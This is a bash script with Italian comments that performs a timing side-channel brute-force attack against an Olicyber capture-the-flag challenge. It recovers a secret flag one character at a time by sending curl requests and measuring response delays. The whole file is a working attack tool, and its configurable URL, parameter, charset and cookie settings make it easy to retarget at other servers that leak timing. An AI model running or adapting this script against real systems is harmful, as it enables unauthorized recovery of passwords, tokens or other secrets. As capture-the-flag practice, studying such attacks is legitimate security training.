#!/usr/bin/env bash
export LC_ALL=C

# ================= CONFIGURAZIONE ESAME =================
URL="http://time-is-key.challs.olicyber.it/"
METODO="POST"              # "POST" oppure "GET"
PARAM="flag"               # Nome del parametro
LUNGHEZZA=6                # 0 se la lunghezza è sconosciuta
PADDING="*"                # Carattere riempitivo
CHARSET="0123456789abcdefghijklmnopqrstuvwxyz"
DELAY="1.0"                # Secondi di ritardo per carattere giusto
TOLLERANZA="0.2"           # Margine per oscillazioni di rete
ERRORE="Sbagliato"         # Testo presente solo quando sbagli ("" per ignorare)
COOKIE=""                  # Es. "PHPSESSID=abc123" se serve autenticazione
# ========================================================

trovata=""
max_pos=$(( LUNGHEZZA > 0 ? LUNGHEZZA : 50 ))

for (( pos=1; pos<=max_pos; pos++ )); do
    soglia=$(awk -v p="$pos" -v d="$DELAY" -v tol="$TOLLERANZA" 'BEGIN { printf "%.3f", (p * d) - tol }')
    trovato_char=0
    vittoria=0

    for (( i=0; i<${#CHARSET}; i++ )); do
        c="${CHARSET:$i:1}"
        tentativo="${trovata}${c}"

        if (( LUNGHEZZA > 0 )); then
            while (( ${#tentativo} < LUNGHEZZA )); do
                tentativo="${tentativo}${PADDING}"
            done
        fi

        curl_args=(-s -w "\n%{time_total}")
        [[ -n "$COOKIE" ]] && curl_args+=(-b "$COOKIE")

        if [[ "$METODO" == "POST" ]]; then
            risposta=$(curl "${curl_args[@]}" -X POST --data-urlencode "${PARAM}=${tentativo}" "$URL")
        else
            risposta=$(curl "${curl_args[@]}" -G --data-urlencode "${PARAM}=${tentativo}" "$URL")
        fi

        # Estrae l'ultima riga (tempo totale di curl) e il corpo della risposta
        durata="${risposta##*$'\n'}"
        body="${risposta%$'\n'*}"

        if [[ -n "$ERRORE" && "$body" != *"$ERRORE"* ]]; then
            vittoria=1
        fi

        ritardo=$(awk -v d="$durata" -v s="$soglia" 'BEGIN { print (d >= s) ? 1 : 0 }')

        if [[ "$vittoria" -eq 1 || "$ritardo" -eq 1 ]]; then
            trovata="${trovata}${c}"
            trovato_char=1
            echo "[+] Posizione ${pos}: ${trovata} (${durata}s)"
            break
        fi
    done

    [[ "$trovato_char" -eq 0 || "$vittoria" -eq 1 ]] && break
done

echo ""
echo "Risultato finale: ${trovata}"
echo "Formato flag:     flag{${trovata}}"